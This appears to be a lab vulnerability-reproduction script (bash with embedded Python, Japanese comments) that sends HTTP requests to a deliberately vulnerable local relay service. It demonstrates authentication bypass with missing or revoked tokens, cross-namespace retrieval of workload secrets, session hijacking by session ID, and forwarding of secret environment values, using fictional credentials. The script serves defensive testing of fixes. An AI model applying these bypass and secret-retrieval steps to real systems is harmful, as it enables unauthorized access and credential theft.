#!/usr/bin/env bash
# 脆弱な main の構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 自作の最小構成と架空データだけを対象にする。第三者のシステムや実在の製品に向けて実行しないこと。
# 欠陥がすべて再現できたら 0 で終わる。途中で拒否された（直っている）場合は、その場所を BLOCKED と表示して 1 で終わる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-48440}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL

for cmd in curl python3; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    sys.exit(1)
sys.exit(0 if isinstance(d, dict) and d.get("service") == "jusnity-relay-ns-lab" and d.get("seed") == "relay-ns-v1" and d.get("deps") == "ok" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-relay-ns-lab did not become ready on ${BASE_URL}. Run 'docker compose up -d --build' first (or another service is using this port)." >&2
  exit 1
fi
echo "  ready"

python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
# 架空の値（workload/seed の中身）。本物の資格情報ではない
B_SECRETS = ("LAB-B-PAYROLL-SECRET-4471", "lab-b-bank-token-0000-demo")
A_SECRETS = ("LAB-A-ORDERS-SECRET-2290", "lab-a-partner-token-0000-demo")
TOK = {"dev-a": "lab-tok-dev-a-7f3c", "dev-b": "lab-tok-dev-b-91d2", "lead": "lab-tok-lead-c04e"}


def call(method, path, auth=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if auth is not None:
        req.add_header("Authorization", auth)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        print(f"ERROR: connection failed: {e}")
        sys.exit(2)
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


def text(obj):
    return obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False)


def blocked(step, st, body):
    print(f"BLOCKED at {step}: HTTP {st} {text(body)[:200]}")
    print("The vulnerable behavior was not reproduced (the relay refused it). This is the expected result after fixing.")
    sys.exit(1)


def register(namespace, auth=None, step="register"):
    st, b = call("POST", "/rpc/register", auth, {"namespace": namespace, "client_name": "reproduce"})
    if st != 200 or not isinstance(b, dict) or not isinstance(b.get("session_id"), str):
        blocked(step, st, b)
    return b["session_id"]


def redirect(session_id, namespace, workload, auth=None, step="redirect"):
    st, b = call("POST", "/rpc/redirects", auth, {"session_id": session_id, "namespace": namespace, "workload": workload})
    if st != 200 or not isinstance(b, dict) or not isinstance(b.get("environment"), dict):
        blocked(step, st, b)
    return b


print("=== [1] Layer 1: the relay accepts callers without a valid identity ===")
for label, auth in (("no Authorization header", None), ("empty Bearer", "Bearer "), ("unknown token", "Bearer lab-tok-unknown-0000"),
                    ("revoked token", "Bearer lab-tok-dev-b-old-2025")):
    sid = register("team-b", auth, step=f"layer1 register ({label})")
    print(f"REPRODUCED Layer 1: register in team-b with {label} -> session {sid[:8]}...")

print("=== [2] Layer 1 + 3: a caller without any identity redirects a workload in team-b and receives its environment ===")
sid = register("team-b", None, step="layer1+3 register (no token)")
r = redirect(sid, "team-b", "payroll-api", None, step="layer1+3 redirect (no token)")
got = [s for s in B_SECRETS if s in text(r)]
if not got:
    blocked("layer1+3 environment", 200, {"environment_keys": sorted(r["environment"])})
print(f"REPRODUCED: anonymous session received team-b secrets {got} (keys: {sorted(r['environment'])})")

print("=== [3] Layer 3: a session registered in team-a redirects a workload in team-b ===")
sid_a = register("team-a", f"Bearer {TOK['dev-a']}", step="layer3 register (dev-a, team-a)")
r = redirect(sid_a, "team-b", "payroll-api", f"Bearer {TOK['dev-a']}", step="layer3 redirect (dev-a -> team-b)")
got = [s for s in B_SECRETS if s in text(r)]
if not got:
    blocked("layer3 environment", 200, {"environment_keys": sorted(r["environment"])})
print(f"REPRODUCED Layer 3: dev-a (grant only in team-a) received team-b secrets {got}")

print("=== [4] Layer 2: another identity drives a session it does not own ===")
sid_b = register("team-b", f"Bearer {TOK['dev-b']}", step="layer2 register (dev-b)")
redirect(sid_b, "team-b", "payroll-api", f"Bearer {TOK['dev-b']}", step="layer2 redirect (dev-b own)")
st, listed = call("GET", f"/rpc/sessions/{sid_b}/redirects", f"Bearer {TOK['lead']}")
if st != 200 or not any(s in text(listed) for s in B_SECRETS):
    blocked("layer2 list by another identity", st, listed)
r = redirect(sid_b, "team-b", "payroll-api", f"Bearer {TOK['lead']}", step="layer2 redirect by another identity")
print("REPRODUCED Layer 2: lead-ops listed and created redirects in dev-b's session (session id was enough)")

print("=== [5] Layer 4: an authorized redirect forwards secret-sourced variables as they are ===")
r = redirect(sid_a, "team-a", "orders-api", f"Bearer {TOK['dev-a']}", step="layer4 redirect (dev-a -> team-a)")
got = [s for s in A_SECRETS if s in text(r)]
if not got:
    blocked("layer4 environment", 200, {"environment_keys": sorted(r["environment"])})
print(f"REPRODUCED Layer 4: secret-sourced values {got} were forwarded with the environment")

print("=== [6] The only gate: namespaces outside the managed list are refused ===")
st, b = call("POST", "/rpc/register", None, {"namespace": "ops-hidden", "client_name": "reproduce"})
if st != 412:
    print(f"FAIL: expected FAILED_PRECONDITION (412) for an unmanaged namespace, got HTTP {st} {text(b)[:200]}")
    sys.exit(1)
print("CONFIRMED: an unmanaged namespace returns FAILED_PRECONDITION (412); a managed namespace was the only condition")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
